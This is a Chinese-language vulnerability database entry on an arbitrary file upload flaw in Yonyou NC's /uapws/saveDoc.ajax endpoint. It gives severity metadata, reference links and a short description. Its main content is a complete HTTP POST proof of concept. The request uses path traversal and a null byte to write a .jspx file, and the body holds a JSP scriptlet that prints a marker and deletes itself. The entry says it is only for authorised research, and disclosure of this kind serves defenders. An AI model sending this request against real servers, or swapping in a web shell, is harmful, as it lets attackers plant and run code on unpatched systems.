---
title: 用友NC /saveDoc.ajax 路径存在任意文件上传漏洞
cve: ''
severity: 高危
type: 文件上传
vendor: 用友
product: 用友NC
published: '2023-03-24'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/39be3b83-d17d-401b-8143-6b3f18b25db2
biupoc_url: https://poc.biu.life/ti/dgppppdO8_KRkUua9R63rrmQol0sjrfaQjYNrTsqJlkOgQlpKF70qt7Gva3E5ZNHY7HRETUGxcKdJDThhXRUL2JwScb1xnj022whR5BmhCLdpO1LFRQ
references:
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-saveDoc.ajax%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136507335
- https://cn-sec.com/archives/2538754.html
- https://blog.csdn.net/qq_36334672/article/details/137110822
---

# 用友NC /saveDoc.ajax 路径存在任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/dgppppdO8_KRkUua9R63rrmQol0sjrfaQjYNrTsqJlkOgQlpKF70qt7Gva3E5ZNHY7HRETUGxcKdJDThhXRUL2JwScb1xnj022whR5BmhCLdpO1LFRQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件上传
- **影响产品**：用友NC
- **收录日期**：2023-03-24
- **PoC 状态**：Public

## 描述

用友NC-Cloud /saveDoc.ajax 路径存在任意文件上传漏洞

## PoC

```http
POST /uapws/saveDoc.ajax?ws=/../../1.jspx%00 HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:109.0) Gecko/20100101 Firefox/118.0
Content-Type: application/x-www-form-urlencoded
Content-Length: 283

content=<hi xmlns:hi="http://java.sun.com/JSP/Page">
      <hi:directive.page import="java.util.*,java.io.*,java.net.*"/>
   <hi:scriptlet>
            out.println("asdaaa!");new java.io.File(application.getRealPath(request.getServletPath())).delete(); 
   </hi:scriptlet>
</hi>
```

独立文件：[`pocs/2023/2023_用友nc-savedoc-ajax-路径存在任意文件上传漏洞.http`](../../pocs/2023/2023_用友nc-savedoc-ajax-路径存在任意文件上传漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/39be3b83-d17d-401b-8143-6b3f18b25db2
- https://github.com/adysec/POC/blob/main/wpoc/%E7%94%A8%E5%8F%8BOA/%E7%94%A8%E5%8F%8BNC-saveDoc.ajax%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/qq_36334672/article/details/136507335
- https://cn-sec.com/archives/2538754.html
- https://blog.csdn.net/qq_36334672/article/details/137110822
